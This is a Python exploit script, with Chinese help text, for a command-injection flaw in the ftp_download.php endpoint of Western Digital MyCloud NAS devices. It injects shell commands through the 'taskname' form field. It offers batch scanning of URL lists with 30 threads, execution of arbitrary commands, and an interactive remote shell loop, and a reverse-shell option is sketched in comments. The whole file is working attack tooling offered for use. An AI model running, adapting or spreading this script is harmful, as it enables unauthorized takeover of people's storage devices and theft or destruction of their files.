import argparse
import re
import textwrap
from multiprocessing.dummy import Pool
import requests
import warnings
import urllib3
from urllib3.exceptions import InsecureRequestWarning

headers = {
    "Content-Type": "application/x-www-form-urlencoded",
    "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.0.0 Safari/537.36",
    "Host": "213.60.33.2",
    "Connection": "close"
}

data = {
    "action": "create",
    "taskname": '";id;"',
    "host": "127.0.0.1",
    "user": "test",
    "pwd": "test",
    "dest_dir": "/tmp",
    "schedule": "0",
    "lang": "en"
}


def main():
    # 关闭警告
    urllib3.disable_warnings(InsecureRequestWarning)
    warnings.filterwarnings("ignore")

    banner = r"""
             __   .__             .__ 
            |__|  |__|    ______  |__|
            |  |  |  |   /  ___/  |  |
            |  |  |  |   \___ \   |  |
        /\__|  |  |__|  /____  >  |__|
        \______|             \/       

            """
    print(banner)

    parser = argparse.ArgumentParser(description='Western Digital MyCloud NAS是一款网络附加存储设备,旨在提供集中存储和共享解决方案。它允许用户在家中或办公室通过网络访问文件,支持多种设备的备份和共享。西部数码NAS ftp_download.php接口存在命令执行漏洞。',
                                     formatter_class=argparse.RawDescriptionHelpFormatter,
                                     epilog=textwrap.dedent("实例：python3 1.py -u http://www.baidu.com"))
    parser.add_argument("-u", "--url", dest="url", help="请输入待检测的URL")
    parser.add_argument("-f", "--file", dest="file", help="请输入一行一个URL的文件地址")
    parser.add_argument("-c", "--exec", dest="exec", help="请输入命令",nargs=argparse.REMAINDER)
    parser.add_argument("-s", "--shell", dest="shell", help="输入I获取shell,输入R反弹shell(反弹shell暂时没实现，以后有时间再加)",)

    args = parser.parse_args()
    if args.exec:
        args.exec = " ".join(args.exec)  #用于处理命令中间有空格的问题

    urls = []  # 空列表，接收文件中的url

    if args.url:
        if args.url and args.exec:
            RCE(update(args.url),args.exec)
        elif args.url and args.shell:
            shell(update(args.url),args.shell)
        else:
            check(update(args.url))
    elif args.file:              #批量检测入口
        try:
            with open(args.file, 'r+') as f:
                for i in f:
                    i = i.strip()
                    urls.append(update(i))
            pool = Pool(30)
            pool.map(check, urls)
        except Exception as e:
            print(e)
    else:
        print('请输入参数')


#处理没有协议头的url
def update(domain):
    if 'http' in domain:
        return domain
    else:
        return f'http://{domain}'

#用于检测漏洞
def check(domain):
    url = f'{domain}/web/addons/ftp_download.php'
    try:
        response = requests.post(url, headers=headers, data=data,verify=False, timeout=5)
        if 'uid' in response.text and response.status_code == 200:
            print(f'[+] {domain} 存在漏洞')
        else:
            print(f'[-] {domain} 不存在漏洞')
    except Exception as e:
        print(f'[!] {domain} 检测出现错误')

def RCE(domain,exec):
    url = f'{domain}/web/addons/ftp_download.php'
    data_shell = {
    "action": "create",
    "taskname": f'";{exec};"',
    "host": "127.0.0.1",
    "user": "test",
    "pwd": "test",
    "dest_dir": "/tmp",
    "schedule": "0",
    "lang": "en"
}
    try:
        response = requests.post(url,headers=headers,data=data_shell,verify=False,timeout=5)
        context = response.text
        pattern = r'-\d+\s+(.*?)\s*\{'
        match = re.search(pattern, context, re.DOTALL)

        if match:
            result = match.group(0)
            # print("提取的内容:")
            # print(repr(result))  # 使用 repr 显示原始内容
            # print("---")
            print(result)
        else:
            print("未找到匹配的内容")
    except Exception as e:
        print(f'命令执行出错')

def shell(domain,shell):
    url = f'{domain}/web/addons/ftp_download.php'

    if shell == 'I':
        while 1:
            exec = input('shell#')
            data_shell = {
                "action": "create",
                "taskname": f'";{exec};"',
                "host": "127.0.0.1",
                "user": "test",
                "pwd": "test",
                "dest_dir": "/tmp",
                "schedule": "0",
                "lang": "en"
            }
            response = requests.post(url, headers=headers, data=data_shell, verify=False, timeout=5)
            context = response.text
            pattern = r'-\d+\s+(.*?)\s*\{'
            match = re.search(pattern, context, re.DOTALL)

            if match:
                result = match.group(0)
                # print("提取的内容:")
                # print(repr(result))  # 使用 repr 显示原始内容
                # print("---")
                print(result)
            else:
                print("未找到匹配的内容")
    # elif shell == 'R':
    #     ip = input('请输入IP:')
    #     port = input('请输入port:')
    #     data_shell = {
    #         "action": "create",
    #         "taskname": f'";;"',
    #         "host": "127.0.0.1",
    #         "user": "test",
    #         "pwd": "test",
    #         "dest_dir": "/tmp",
    #         "schedule": "0",
    #         "lang": "en"
    #     }
    #     response = requests.post(url, headers=headers, data=data_shell, verify=False)



if __name__ == '__main__':
    main()